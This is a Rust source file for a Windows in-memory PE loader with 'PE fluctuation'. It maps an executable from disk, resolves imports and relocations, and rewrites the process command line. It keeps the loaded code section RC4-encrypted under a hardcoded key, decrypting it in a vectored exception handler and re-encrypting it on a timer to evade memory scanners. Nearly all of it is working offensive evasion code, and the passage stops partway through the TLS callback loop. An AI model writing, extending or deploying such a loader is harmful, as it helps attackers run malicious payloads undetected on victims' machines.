#![no_std]
#![no_main]
#![allow(static_mut_refs)]

// Modular structure
mod debug;          // Debug console and PRINT! macro for no_std
mod Common;         // Linker intrinsics (memset, memcpy, memcmp) and string utilities

use core::mem::zeroed;
use core::ops::Add;
use core::panic::PanicInfo;
use core::ptr::{addr_of, addr_of_mut, null_mut};
use winapi::ctypes::{c_char, c_int, c_uint};
use winapi::shared::basetsd::{SIZE_T, ULONG_PTR};
use winapi::shared::minwindef::{BOOL, DWORD, FALSE, HIWORD, HMODULE, LOWORD, LPVOID, PBYTE, TRUE, WORD};
use winapi::shared::ntdef::WCHAR;
use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
use winapi::um::winnt::{BOOLEAN, DLL_PROCESS_ATTACH, EXCEPTION_POINTERS, FILE_ATTRIBUTE_NORMAL, GENERIC_READ, HANDLE, HEAP_ZERO_MEMORY, IMAGE_BASE_RELOCATION, IMAGE_DIRECTORY_ENTRY_BASERELOC, IMAGE_DIRECTORY_ENTRY_EXCEPTION, IMAGE_DIRECTORY_ENTRY_EXPORT, IMAGE_DIRECTORY_ENTRY_IMPORT, IMAGE_DIRECTORY_ENTRY_TLS, IMAGE_FILE_DLL, IMAGE_IMPORT_DESCRIPTOR, IMAGE_NT_HEADERS, IMAGE_NT_SIGNATURE, IMAGE_ORDINAL, IMAGE_REL_BASED_ABSOLUTE, IMAGE_REL_BASED_DIR64, IMAGE_REL_BASED_HIGHLOW, IMAGE_REL_BASED_HIGH, IMAGE_REL_BASED_LOW, IMAGE_RUNTIME_FUNCTION_ENTRY, IMAGE_SCN_MEM_EXECUTE, IMAGE_SCN_MEM_READ, IMAGE_SCN_MEM_WRITE, IMAGE_SECTION_HEADER, IMAGE_SNAP_BY_ORDINAL, LONG, LPCSTR, LPSTR, MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE, PAGE_READONLY, PAGE_READWRITE, PIMAGE_BASE_RELOCATION, PIMAGE_DATA_DIRECTORY, PIMAGE_DOS_HEADER, PIMAGE_IMPORT_BY_NAME, PIMAGE_IMPORT_DESCRIPTOR, PIMAGE_NT_HEADERS, PIMAGE_RUNTIME_FUNCTION_ENTRY, PIMAGE_SECTION_HEADER, PIMAGE_THUNK_DATA, PIMAGE_TLS_CALLBACK, PIMAGE_TLS_DIRECTORY, PVOID, ULONGLONG, PIMAGE_EXPORT_DIRECTORY};
use winapi::um::fileapi::{CreateFileA, GetFileSize, ReadFile, INVALID_FILE_SIZE, OPEN_EXISTING};
use winapi::um::heapapi::{GetProcessHeap, HeapAlloc, HeapFree};
use crate::Common::{strlen, strcmp, strrchr, memcpy, wcslen, strcat, strcpy};
use crate::debug::getchar;
use winapi::um::libloaderapi::{GetProcAddress, LoadLibraryA};
use winapi::um::memoryapi::{VirtualAlloc, VirtualProtect};
use winapi::um::minwinbase::EXCEPTION_ACCESS_VIOLATION;
use winapi::vc::excpt::EXCEPTION_CONTINUE_SEARCH;
use winapi::um::threadpoollegacyapiset::{CreateTimerQueue, CreateTimerQueueTimer};
use winapi::vc::excpt::EXCEPTION_CONTINUE_EXECUTION;
use winapi::um::errhandlingapi::AddVectoredExceptionHandler;
use winapi::um::processenv::GetCommandLineW;
use winapi::um::shellapi::CommandLineToArgvW;
use winapi::um::processthreadsapi::ExitProcess;
use winapi::um::synchapi::WaitForSingleObject;
use winapi::um::winbase::{lstrcpyW, LocalFree, INFINITE};
use winapi::um::errhandlingapi::GetLastError;
use winapi::um::winuser::wsprintfW;
// ============================================================================
// CONSTANTS
// ============================================================================

const RC4_KEY_SIZE: usize = 0x10;
const EXEC_WAIT: u32 = 1;

// ============================================================================
// GLOBALS
// ============================================================================

static mut g_uPeRXAddress: ULONG_PTR = 0;
static mut g_sPeRXSize: SIZE_T = 0;
static mut g_hTimer: HANDLE = core::ptr::null_mut();
static mut g_hTimerQueue: HANDLE = core::ptr::null_mut();

// ============================================================================
// MACROS
// ============================================================================

#[macro_export]
#[allow(non_snake_case)]
macro_rules! PRINT_WINAPI_ERR {
    ($api_name:expr) => {{
        unsafe {
            let error_code = GetLastError();
            #[cfg(feature = "std_debug")]
            PRINT!("[!] %s Failed With Error: %d\n", $api_name, error_code);
        }
    }};
}

unsafe fn print_section_name_cstr(section: *const IMAGE_SECTION_HEADER) -> *const c_char {
    static mut BUFFER: [c_char; 9] = [0; 9];
    let name = &(*section).Name;
    for i in 0..8 {
        BUFFER[i] = name[i] as c_char;
        if name[i] == 0 { break; }
    }
    BUFFER[8] = 0;
    &BUFFER[0] as *const c_char
}

// ============================================================================
// PURE RUST RC4
// ============================================================================

unsafe fn rc4_crypt(key: &[u8], data: *mut u8, len: usize) {
    let mut s: [u8; 256] = core::array::from_fn(|i| i as u8);
    let mut j: u8 = 0;
    for i in 0..256u16 {
        j = j.wrapping_add(s[i as usize]).wrapping_add(key[i as usize % key.len()]);
        s.swap(i as usize, j as usize);
    }
    let mut i: u8 = 0;
    j = 0;
    for k in 0..len {
        i = i.wrapping_add(1);
        j = j.wrapping_add(s[i as usize]);
        s.swap(i as usize, j as usize);
        *data.add(k) ^= s[s[i as usize].wrapping_add(s[j as usize]) as usize];
    }
}

// ============================================================================
// PE STRUCTURES
// ============================================================================

#[allow(non_snake_case)]
#[allow(non_camel_case_types)]
#[repr(C)]
struct PE_HDRS {
    pFileBuffer: PBYTE,
    dwFileSize: DWORD,
    pImgNtHdrs: PIMAGE_NT_HEADERS,
    pImgSecHdr: PIMAGE_SECTION_HEADER,
    pEntryImportDataDir: PIMAGE_DATA_DIRECTORY,
    pEntryBaseRelocDataDir: PIMAGE_DATA_DIRECTORY,
    pEntryTLSDataDir: PIMAGE_DATA_DIRECTORY,
    pEntryExceptionDataDir: PIMAGE_DATA_DIRECTORY,
    pEntryExportDataDir: PIMAGE_DATA_DIRECTORY,
}

type PPE_HDRS = *mut PE_HDRS;

// ============================================================================
// PE HEADER UTILITIES
// ============================================================================

#[allow(non_snake_case)]
unsafe fn IMAGE_FIRST_SECTION(nt_header: *mut IMAGE_NT_HEADERS) -> *mut IMAGE_SECTION_HEADER {
    let optional_header_offset = core::mem::offset_of!(IMAGE_NT_HEADERS, OptionalHeader);
    let size_of_optional_header = (*nt_header).FileHeader.SizeOfOptionalHeader as usize;
    (nt_header as *mut u8)
        .add(optional_header_offset)
        .add(size_of_optional_header) as *mut IMAGE_SECTION_HEADER
}

// ============================================================================
// ReadFileFromDisk
// ============================================================================

#[allow(non_snake_case)]
unsafe fn ReadFileFromDisk(cFileName: LPCSTR, ppBuffer: *mut PBYTE, pdwFileSize: *mut DWORD) -> BOOL {
    let mut hFile: HANDLE = INVALID_HANDLE_VALUE;
    let mut pBufer: PBYTE = core::ptr::null_mut();
    let mut dwFileSize: DWORD = 0x00;
    let mut dwNumberOfBytesRead: DWORD = 0x00;

    hFile = CreateFileA(cFileName, GENERIC_READ, 0x00, core::ptr::null_mut(),
                        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, core::ptr::null_mut());
    if hFile == INVALID_HANDLE_VALUE {
        PRINT_WINAPI_ERR!("CreateFileA");
        return FALSE;
    }

    dwFileSize = GetFileSize(hFile, core::ptr::null_mut());
    if dwFileSize == INVALID_FILE_SIZE {
        PRINT_WINAPI_ERR!("GetFileSize");
        CloseHandle(hFile);
        return FALSE;
    }

    pBufer = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwFileSize as SIZE_T) as PBYTE;
    if pBufer.is_null() {
        PRINT_WINAPI_ERR!("HeapAlloc");
        CloseHandle(hFile);
        return FALSE;
    }

    if ReadFile(hFile, pBufer as LPVOID, dwFileSize, addr_of_mut!(dwNumberOfBytesRead),
                core::ptr::null_mut()) == FALSE || dwFileSize != dwNumberOfBytesRead {
        PRINT_WINAPI_ERR!("ReadFile");
        HeapFree(GetProcessHeap(), 0x00, pBufer as *mut _);
        CloseHandle(hFile);
        return FALSE;
    }

    *ppBuffer = pBufer;
    *pdwFileSize = dwFileSize;

    CloseHandle(hFile);
    TRUE
}

// ============================================================================
// InitializePeStruct
// ============================================================================

#[allow(non_snake_case)]
unsafe fn InitializePeStruct(pPeHdrs: PPE_HDRS, pFileBuffer: PBYTE, dwFileSize: DWORD) -> BOOL {
    if pPeHdrs.is_null() || pFileBuffer.is_null() || dwFileSize == 0 {
        return FALSE;
    }

    (*pPeHdrs).pFileBuffer = pFileBuffer;
    (*pPeHdrs).dwFileSize = dwFileSize;
    (*pPeHdrs).pImgNtHdrs = (pFileBuffer.add((*(pFileBuffer as PIMAGE_DOS_HEADER)).e_lfanew as usize))
        as PIMAGE_NT_HEADERS;

    if (*(*pPeHdrs).pImgNtHdrs).Signature != IMAGE_NT_SIGNATURE {
        return FALSE;
    }

    (*pPeHdrs).pImgSecHdr = IMAGE_FIRST_SECTION((*pPeHdrs).pImgNtHdrs);
    (*pPeHdrs).pEntryImportDataDir = addr_of!((*(*pPeHdrs).pImgNtHdrs).OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT as usize]) as PIMAGE_DATA_DIRECTORY;
    (*pPeHdrs).pEntryBaseRelocDataDir = addr_of!((*(*pPeHdrs).pImgNtHdrs).OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC as usize]) as PIMAGE_DATA_DIRECTORY;
    (*pPeHdrs).pEntryTLSDataDir = addr_of!((*(*pPeHdrs).pImgNtHdrs).OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS as usize]) as PIMAGE_DATA_DIRECTORY;
    (*pPeHdrs).pEntryExceptionDataDir = addr_of!((*(*pPeHdrs).pImgNtHdrs).OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION as usize]) as PIMAGE_DATA_DIRECTORY;
    (*pPeHdrs).pEntryExportDataDir = addr_of!((*(*pPeHdrs).pImgNtHdrs).OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT as usize]) as PIMAGE_DATA_DIRECTORY;

    TRUE
}

// ============================================================================
// FixImportAddressTable
// ============================================================================

#[allow(non_snake_case)]
unsafe fn FixImportAddressTable(pEntryImportDataDir: PIMAGE_DATA_DIRECTORY, pPeBaseAddress: PBYTE) -> BOOL {

    let mut pImgDescriptor: PIMAGE_IMPORT_DESCRIPTOR = core::ptr::null_mut();

    for i in (0..(*pEntryImportDataDir).Size as usize).step_by(size_of::<IMAGE_IMPORT_DESCRIPTOR>()) {
        pImgDescriptor = (pPeBaseAddress.add((*pEntryImportDataDir).VirtualAddress as usize))
            .add(i) as PIMAGE_IMPORT_DESCRIPTOR;

        if (*(*pImgDescriptor).u.OriginalFirstThunk() == 0) && ((*pImgDescriptor).FirstThunk == 0) {
            break;
        }

        let cDllName: LPSTR = pPeBaseAddress.add((*pImgDescriptor).Name as usize) as LPSTR;
        let uOriginalFirstThunkRVA: ULONG_PTR = (*(*pImgDescriptor).u.OriginalFirstThunk()) as ULONG_PTR;
        let uFirstThunkRVA: ULONG_PTR = (*pImgDescriptor).FirstThunk as ULONG_PTR;
        let mut ImgThunkSize: SIZE_T = 0x00;
        let mut hModule: HMODULE = core::ptr::null_mut();

        hModule = LoadLibraryA(cDllName);
        if hModule.is_null() {
            PRINT_WINAPI_ERR!("LoadLibraryA");
            return FALSE;
        }

        loop {
            let pOriginalFirstThunk: PIMAGE_THUNK_DATA =
                (pPeBaseAddress.add(uOriginalFirstThunkRVA)).add(ImgThunkSize) as PIMAGE_THUNK_DATA;
            let pFirstThunk: PIMAGE_THUNK_DATA =
                (pPeBaseAddress.add(uFirstThunkRVA)).add(ImgThunkSize) as PIMAGE_THUNK_DATA;
            let mut pImgImportByName: PIMAGE_IMPORT_BY_NAME = core::ptr::null_mut();
            let mut pFuncAddress: ULONG_PTR = 0;

            if (*((*pOriginalFirstThunk).u1.Function()) == 0) && (*((*pFirstThunk).u1.Function()) == 0) {
                break;
            }

            if IMAGE_SNAP_BY_ORDINAL(*(*pOriginalFirstThunk).u1.Ordinal()) {
                pFuncAddress = GetProcAddress(hModule,
                    IMAGE_ORDINAL(*(*pOriginalFirstThunk).u1.Ordinal()) as LPCSTR) as ULONG_PTR;
                if pFuncAddress == 0 { return FALSE; }
            } else {
                pImgImportByName = (pPeBaseAddress.add((*(*pOriginalFirstThunk).u1.AddressOfData()) as usize))
                    as PIMAGE_IMPORT_BY_NAME;
                pFuncAddress = GetProcAddress(hModule,
                    (*pImgImportByName).Name.as_ptr() as LPCSTR) as ULONG_PTR;
                if pFuncAddress == 0 { return FALSE; }
            }

            *((*pFirstThunk).u1.Function_mut()) = pFuncAddress as ULONGLONG;
            ImgThunkSize += size_of::<PIMAGE_THUNK_DATA>();
        }
    }

    TRUE
}

// ============================================================================
// FixReloc (preserved from LocalPeExec)
// ============================================================================

#[allow(non_snake_case)]
unsafe fn FixReloc(pEntryBaseRelocDataDir: PIMAGE_DATA_DIRECTORY,
                   pPeBaseAddress: ULONG_PTR,
                   pPreferableAddress: ULONG_PTR) -> BOOL {

    if (*pEntryBaseRelocDataDir).VirtualAddress == 0 || (*pEntryBaseRelocDataDir).Size == 0 {
        return TRUE;
    }

    let delta = pPeBaseAddress as i64 - pPreferableAddress as i64;

    if delta == 0 {
        return TRUE;
    }

    let mut pRelocBlock = (pPeBaseAddress + (*pEntryBaseRelocDataDir).VirtualAddress as ULONG_PTR)
        as PIMAGE_BASE_RELOCATION;

    while (*pRelocBlock).VirtualAddress != 0 && (*pRelocBlock).SizeOfBlock != 0 {
        let entries_count = ((*pRelocBlock).SizeOfBlock as usize - size_of::<IMAGE_BASE_RELOCATION>())
            / size_of::<u16>();

        let pEntries = (pRelocBlock as ULONG_PTR + size_of::<IMAGE_BASE_RELOCATION>())
            as *const u16;

        for i in 0..entries_count {
            let entry = *pEntries.add(i);
            if entry == 0 {
                continue;
            }

            let reloc_type = (entry >> 12) as u8;
            let reloc_offset = (entry & 0xFFF) as u32;

            let fixup_address = pPeBaseAddress + (*pRelocBlock).VirtualAddress as ULONG_PTR
                + reloc_offset as ULONG_PTR;

            match reloc_type as u16 {
                IMAGE_REL_BASED_ABSOLUTE => {}
                IMAGE_REL_BASED_HIGHLOW => {
                    let ptr = fixup_address as *mut u32;
                    *ptr = (*ptr as u32).wrapping_add(delta as u32);
                }
                IMAGE_REL_BASED_DIR64 => {
                    let ptr = fixup_address as *mut u64;
                    *ptr = (*ptr as i64).wrapping_add(delta) as u64;
                }
                IMAGE_REL_BASED_HIGH => {
                    let ptr = fixup_address as *mut u16;
                    *ptr = (*ptr as u16).wrapping_add((delta >> 16) as u16);
                }
                IMAGE_REL_BASED_LOW => {
                    let ptr = fixup_address as *mut u16;
                    *ptr = (*ptr as u16).wrapping_add((delta & 0xFFFF) as u16);
                }
                _ => {}
            }
        }

        pRelocBlock = (pRelocBlock as ULONG_PTR + (*pRelocBlock).SizeOfBlock as ULONG_PTR)
            as PIMAGE_BASE_RELOCATION;
    }

    TRUE
}

// ============================================================================
// FixMemPermissions (preserved from LocalPeExec + PeFluctuation addition)
// ============================================================================

#[allow(non_snake_case)]
unsafe fn FixMemPermissions(pPeBaseAddress: ULONG_PTR,
                            pImgNtHdrs: PIMAGE_NT_HEADERS,
                            pImgSecHdr: PIMAGE_SECTION_HEADER) -> BOOL {

    let num_sections = (*pImgNtHdrs).FileHeader.NumberOfSections;

    for i in 0..num_sections as usize {
        let section = &*pImgSecHdr.add(i);

        if section.SizeOfRawData == 0 || section.VirtualAddress == 0 {
            continue;
        }

        let mut protection: DWORD = 0;
        let chars = section.Characteristics;

        if (chars & IMAGE_SCN_MEM_EXECUTE) != 0 {
            if (chars & IMAGE_SCN_MEM_WRITE) != 0 {
                protection = PAGE_EXECUTE_READWRITE;
            } else if (chars & IMAGE_SCN_MEM_READ) != 0 {
                protection = PAGE_EXECUTE_READ;

                // [PEFLUCTUATION ADDITION] - Capture first RX section for encrypt/decrypt cycle
                if g_uPeRXAddress == 0 {
                    g_uPeRXAddress = pPeBaseAddress + section.VirtualAddress as ULONG_PTR;
                }
                if g_sPeRXSize == 0 {
                    g_sPeRXSize = section.SizeOfRawData as SIZE_T;
                }
                // [END PEFLUCTUATION ADDITION]

            } else {
                protection = PAGE_EXECUTE;
            }
        } else {
            if (chars & IMAGE_SCN_MEM_WRITE) != 0 {
                protection = PAGE_READWRITE;
            } else if (chars & IMAGE_SCN_MEM_READ) != 0 {
                protection = PAGE_READONLY;
            } else {
                protection = 0;
            }
        }

        if protection == 0 {
            continue;
        }

        let section_address = pPeBaseAddress + section.VirtualAddress as ULONG_PTR;
        let mut old_protection: DWORD = 0;

        if VirtualProtect(section_address as PVOID,
                          *(section.Misc.VirtualSize()) as SIZE_T,
                          protection,
                          &mut old_protection) == FALSE {
            PRINT_WINAPI_ERR!("VirtualProtect");
            return FALSE;
        }
    }

    TRUE
}

// ============================================================================
// FetchExportedFunctionAddress (from LocalPeExec)
// ============================================================================

#[allow(non_snake_case)]
unsafe fn FetchExportedFunctionAddress(
    pEntryExportDataDir: PIMAGE_DATA_DIRECTORY,
    pPeBaseAddress: ULONG_PTR,
    cFuncName: LPCSTR,
) -> PVOID {
    let pImgExportDir = (pPeBaseAddress + (*pEntryExportDataDir).VirtualAddress as ULONG_PTR) as PIMAGE_EXPORT_DIRECTORY;
    let FunctionNameArray    = (pPeBaseAddress + (*pImgExportDir).AddressOfNames        as ULONG_PTR) as *const DWORD;
    let FunctionAddressArray = (pPeBaseAddress + (*pImgExportDir).AddressOfFunctions    as ULONG_PTR) as *const DWORD;
    let FunctionOrdinalArray = (pPeBaseAddress + (*pImgExportDir).AddressOfNameOrdinals as ULONG_PTR) as *const u16;
    for i in 0..(*pImgExportDir).NumberOfFunctions as usize {
        let pFunctionName    = (pPeBaseAddress + *FunctionNameArray.add(i) as ULONG_PTR) as LPCSTR;
        let pFunctionAddress = (pPeBaseAddress + *FunctionAddressArray.add(*FunctionOrdinalArray.add(i) as usize) as ULONG_PTR) as PVOID;
        if strcmp(cFuncName, pFunctionName) == 0 {
            return pFunctionAddress;
        }
    }
    core::ptr::null_mut()
}

// ============================================================================
// CharStringToWCharString (from LocalPeExec)
// ============================================================================

#[allow(non_snake_case)]
unsafe fn CharStringToWCharString(Destination: *mut WCHAR, Source: *mut c_char, MaximumAllowed: SIZE_T) -> SIZE_T {
    let mut Length = MaximumAllowed as isize;
    let mut dst = Destination;
    let mut src = Source;
    loop {
        Length -= 1;
        if Length < 0 { break; }
        let ch = *src as WCHAR;
        *dst = ch;
        dst = dst.add(1);
        src = src.add(1);
        if ch == 0 { return MaximumAllowed - Length as SIZE_T - 1; }
    }
    MaximumAllowed - Length as SIZE_T
}

// ============================================================================
// FixArguments - patches PEB CommandLine (from LocalPeExec)
// ============================================================================

#[repr(C)]
struct UNICODE_STRING_RAW {
    Length:        u16,
    MaximumLength: u16,
    _pad:          [u8; 4],
    Buffer:        *mut WCHAR,
}

#[repr(C)]
struct RTL_PARAMS_RAW {
    _skip:         [u8; 96],
    ImagePathName: UNICODE_STRING_RAW,
    CommandLine:   UNICODE_STRING_RAW,
}

#[repr(C)]
struct PEB_RAW {
    _skip:             [u8; 32],
    ProcessParameters: *mut RTL_PARAMS_RAW,
}

#[allow(non_snake_case)]
unsafe fn FixArguments(cArgumentsToPass: Option<LPCSTR>) {
    let peb: *mut PEB_RAW;
    core::arch::asm!("mov {}, gs:[0x60]", out(reg) peb, options(nostack, readonly));
    let pParam = (*peb).ProcessParameters;

    let buf = (*pParam).CommandLine.Buffer;
    let len = (*pParam).CommandLine.Length as usize / 2;
    for k in 0..len { *buf.add(k) = 0; }

    if let Some(args) = cArgumentsToPass {
        let args_len   = strlen(args as *mut c_char);
        let wargs_size = args_len * size_of::<WCHAR>() + size_of::<WCHAR>();
        let wArgumentsToPass = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, wargs_size) as *mut WCHAR;
        if wArgumentsToPass.is_null() { return; }
        CharStringToWCharString(wArgumentsToPass, args as *mut c_char, wargs_size);

        let img_buf   = (*pParam).ImagePathName.Buffer;
        let img_len   = (*pParam).ImagePathName.Length as usize / 2;
        let wargs_len = wcslen(wArgumentsToPass);
        let new_size  = (img_len + wargs_len + 8) * size_of::<WCHAR>();
        let wNewCommand = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, new_size) as *mut WCHAR;
        if wNewCommand.is_null() {
            HeapFree(GetProcessHeap(), 0, wArgumentsToPass as *mut _);
            return;
        }
        let fmt: [u16; 8] = [b'"' as u16, b'%' as u16, b's' as u16, b'"' as u16,
            b' ' as u16, b'%' as u16, b's' as u16, 0u16];
        wsprintfW(wNewCommand, fmt.as_ptr(), img_buf, wArgumentsToPass);
        lstrcpyW((*pParam).CommandLine.Buffer, wNewCommand);
        let new_wlen  = wcslen((*pParam).CommandLine.Buffer);
        let new_bytes = (new_wlen * size_of::<WCHAR>() + size_of::<WCHAR>()) as u16;
        (*pParam).CommandLine.Length        = new_bytes;
        (*pParam).CommandLine.MaximumLength = new_bytes + size_of::<WCHAR>() as u16;
        HeapFree(GetProcessHeap(), 0, wArgumentsToPass as *mut _);
        HeapFree(GetProcessHeap(), 0, wNewCommand as *mut _);
    } else {
        lstrcpyW((*pParam).CommandLine.Buffer, (*pParam).ImagePathName.Buffer);
        let new_wlen  = wcslen((*pParam).CommandLine.Buffer);
        let new_bytes = (new_wlen * size_of::<WCHAR>() + size_of::<WCHAR>()) as u16;
        (*pParam).CommandLine.Length        = new_bytes;
        (*pParam).CommandLine.MaximumLength = new_bytes + size_of::<WCHAR>() as u16;
    }
}

// ============================================================================
// Rc4EncryptDecrypt
// ============================================================================

#[allow(non_snake_case)]
unsafe fn Rc4EncryptDecrypt(pBuffer: PBYTE, dwBufferLen: DWORD, bDecrypt: BOOL) -> BOOL {

    let Rc4Key: [u8; RC4_KEY_SIZE] = [
        0xFF, 0xDD, 0x79, 0x7F, 0x03, 0xA5, 0x87, 0xEF,
        0x71, 0x4D, 0xDB, 0x7D, 0xF4, 0x47, 0x77, 0x01,
    ];
    let mut dwOldProtection: DWORD = 0x00;

    if pBuffer.is_null() || dwBufferLen == 0 {
        return FALSE;
    }

    // 1. Change memory permissions to RW
    if VirtualProtect(pBuffer as PVOID, dwBufferLen as SIZE_T, PAGE_READWRITE, &mut dwOldProtection) == FALSE {
        PRINT_WINAPI_ERR!("VirtualProtect [1]");
        return FALSE;
    }

    // 2. Encrypt/Decrypt using pure Rust RC4
    rc4_crypt(&Rc4Key, pBuffer, dwBufferLen as usize);

    // 3. Set memory permissions to RO (encrypt) or RX (decrypt)
    if VirtualProtect(
        pBuffer as PVOID,
        dwBufferLen as SIZE_T,
        if bDecrypt == TRUE { PAGE_EXECUTE_READ } else { PAGE_READONLY },
        &mut dwOldProtection,
    ) == FALSE {
        PRINT_WINAPI_ERR!("VirtualProtect [2]");
        return FALSE;
    }

    TRUE
}

// ============================================================================
// ObfuscationTimerCallback
// ============================================================================

#[allow(non_snake_case)]
unsafe extern "system" fn ObfuscationTimerCallback(lpParameter: PVOID, TimerOrWaitFired: BOOLEAN) {
    Rc4EncryptDecrypt(g_uPeRXAddress as PBYTE, g_sPeRXSize as DWORD, FALSE);
}

// ============================================================================
// VectoredExceptionHandler
// ============================================================================

#[allow(non_snake_case)]
unsafe extern "system" fn VectoredExceptionHandler(pExceptionInfo: *mut EXCEPTION_POINTERS) -> LONG {

    if (*(*pExceptionInfo).ExceptionRecord).ExceptionCode == EXCEPTION_ACCESS_VIOLATION {

        if (*(*pExceptionInfo).ExceptionRecord).ExceptionAddress as ULONG_PTR >= g_uPeRXAddress
            && (*(*pExceptionInfo).ExceptionRecord).ExceptionAddress as ULONG_PTR <= (g_uPeRXAddress + g_sPeRXSize)
        {
            let mut dwOldProtection: DWORD = 0x00;

            if g_hTimerQueue.is_null() || g_hTimer.is_null() {
                return EXCEPTION_CONTINUE_SEARCH;
            }

            if Rc4EncryptDecrypt(g_uPeRXAddress as PBYTE, g_sPeRXSize as DWORD, TRUE) == FALSE {
                return EXCEPTION_CONTINUE_SEARCH;
            }

            if CreateTimerQueueTimer(
                &mut g_hTimer,
                g_hTimerQueue,
                Some(ObfuscationTimerCallback),
                core::ptr::null_mut(),
                EXEC_WAIT * 1000,
                0x00,
                0x00,
            ) == FALSE {
                PRINT_WINAPI_ERR!("CreateTimerQueueTimer");
                return EXCEPTION_CONTINUE_SEARCH;
            }

            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }

    EXCEPTION_CONTINUE_SEARCH
}

// ============================================================================
// InjectLocalPE
// ============================================================================

type DLLMAIN = unsafe extern "system" fn(winapi::shared::minwindef::HINSTANCE, DWORD, LPVOID) -> BOOL;

#[allow(non_snake_case)]
unsafe fn InjectLocalPE(pPeHdrs: PPE_HDRS,
                        cExportedFuncName: Option<LPCSTR>,
                        cArguments: Option<LPCSTR>) -> BOOL {

    let mut pPeBaseAddress: PBYTE = core::ptr::null_mut();
    let mut pEntryPoint: PVOID = core::ptr::null_mut();
    let mut pVeHandler: PVOID = core::ptr::null_mut();

    // 1. Allocate memory for the PE
    pPeBaseAddress = VirtualAlloc(
        core::ptr::null_mut(),
        (*(*pPeHdrs).pImgNtHdrs).OptionalHeader.SizeOfImage as SIZE_T,
        MEM_RESERVE | MEM_COMMIT,
        PAGE_READWRITE,
    ) as PBYTE;
    if pPeBaseAddress.is_null() {
        PRINT_WINAPI_ERR!("VirtualAlloc");
        return FALSE;
    }

    #[cfg(feature = "std_debug")] {
        PRINT!("[i] Base Address: 0x%p \n", pPeBaseAddress as u64);
        PRINT!("[i] Image Size: %d \n", (*(*pPeHdrs).pImgNtHdrs).OptionalHeader.SizeOfImage);
    }

    // 2. Copy PE headers
    let headers_size = (*(*pPeHdrs).pImgNtHdrs).OptionalHeader.SizeOfHeaders as usize;
    memcpy(pPeBaseAddress as PVOID, (*pPeHdrs).pFileBuffer as PVOID, headers_size);

    // 3. Copy PE sections
    for i in 0..(*(*pPeHdrs).pImgNtHdrs).FileHeader.NumberOfSections as usize {
        memcpy(
            (pPeBaseAddress.add((*(*pPeHdrs).pImgSecHdr.add(i)).VirtualAddress as usize)) as PVOID,
            ((*pPeHdrs).pFileBuffer.add((*(*pPeHdrs).pImgSecHdr.add(i)).PointerToRawData as usize)) as PVOID,
            (*(*pPeHdrs).pImgSecHdr.add(i)).SizeOfRawData as usize,
        );
    }

    // 4. Fix IAT
    #[cfg(feature = "std_debug")]
    PRINT!("[i] Resolving Imports ...");
    if FixImportAddressTable((*pPeHdrs).pEntryImportDataDir, pPeBaseAddress) == FALSE {
        return FALSE;
    }
    #[cfg(feature = "std_debug")]
    PRINT!("[+] DONE \n");

    // 5. Apply relocations
    #[cfg(feature = "std_debug")]
    PRINT!("[i] Resolving Relocations ...");
    if FixReloc(
        (*pPeHdrs).pEntryBaseRelocDataDir,
        pPeBaseAddress as ULONG_PTR,
        (*(*pPeHdrs).pImgNtHdrs).OptionalHeader.ImageBase as ULONG_PTR,
    ) == FALSE {
        return FALSE;
    }
    #[cfg(feature = "std_debug")]
    PRINT!("[+] DONE \n");

    // 6. Set memory permissions (captures g_uPeRXAddress and g_sPeRXSize)
    #[cfg(feature = "std_debug")]
    PRINT!("[i] Setting Memory Permissions ...");
    if FixMemPermissions(
        pPeBaseAddress as ULONG_PTR,
        (*pPeHdrs).pImgNtHdrs,
        (*pPeHdrs).pImgSecHdr,
    ) == FALSE {
        return FALSE;
    }
    #[cfg(feature = "std_debug")]
    PRINT!("[+] DONE \n");

    #[cfg(feature = "std_debug")]
    PRINT!("[i] Performing PE Fluctuation on: 0x%p [ %ld ]\n", g_uPeRXAddress as u64, g_sPeRXSize);

    if g_uPeRXAddress == 0 || g_sPeRXSize == 0 {
        return FALSE;
    }

    // 7. Register PE's exception handlers (if exists)
    if (*(*pPeHdrs).pEntryExceptionDataDir).Size != 0 {
        #[cfg(feature = "std_debug")]
        PRINT!("[i] Registering PE's Exception Handlers ... ");
        let pImgRuntimeFuncEntry: PIMAGE_RUNTIME_FUNCTION_ENTRY = (pPeBaseAddress as ULONG_PTR
            + (*(*pPeHdrs).pEntryExceptionDataDir).VirtualAddress as ULONG_PTR)
            as PIMAGE_RUNTIME_FUNCTION_ENTRY;
        if winapi::um::winnt::RtlAddFunctionTable(
            pImgRuntimeFuncEntry,
            ((*(*pPeHdrs).pEntryExceptionDataDir).Size as usize / size_of::<IMAGE_RUNTIME_FUNCTION_ENTRY>()) as DWORD,
            pPeBaseAddress as u64,
        ) == 0 {
            PRINT_WINAPI_ERR!("RtlAddFunctionTable");
        }
        #[cfg(feature = "std_debug")]
        PRINT!("[+] DONE \n");
    }

    // 8. Register VEH for PeFluctuation
    pVeHandler = AddVectoredExceptionHandler(0x01, Some(VectoredExceptionHandler));
    if pVeHandler.is_null() {
        PRINT_WINAPI_ERR!("AddVectoredExceptionHandler");
        return FALSE;
    }

    // 9. Execute TLS callbacks (if exists)
    if (*(*pPeHdrs).pEntryTLSDataDir).Size != 0 {
        #[cfg(feature = "std_debug")]
        PRINT!("[i] Executing TLS Callbacks ... ");
        let pImgTlsDirectory: PIMAGE_TLS_DIRECTORY = (pPeBaseAddress as ULONG_PTR
            + (*(*pPeHdrs).pEntryTLSDataDir).VirtualAddress as ULONG_PTR)
            as PIMAGE_TLS_DIRECTORY;
        let mut pImgTlsCallback: *mut PIMAGE_TLS_CALLBACK = (*pImgTlsDirectory).AddressOfCallBacks as *mut PIMAGE_TLS_CALLBACK;
        while !(*pImgTlsCallback).is_none() {
            if let Some(cb) = *pImgTlsCallback {
                cb(pPeBaseAddress as LPVOID, DLL_PROCESS_ATTACH, core::ptr::null_mut());
            }
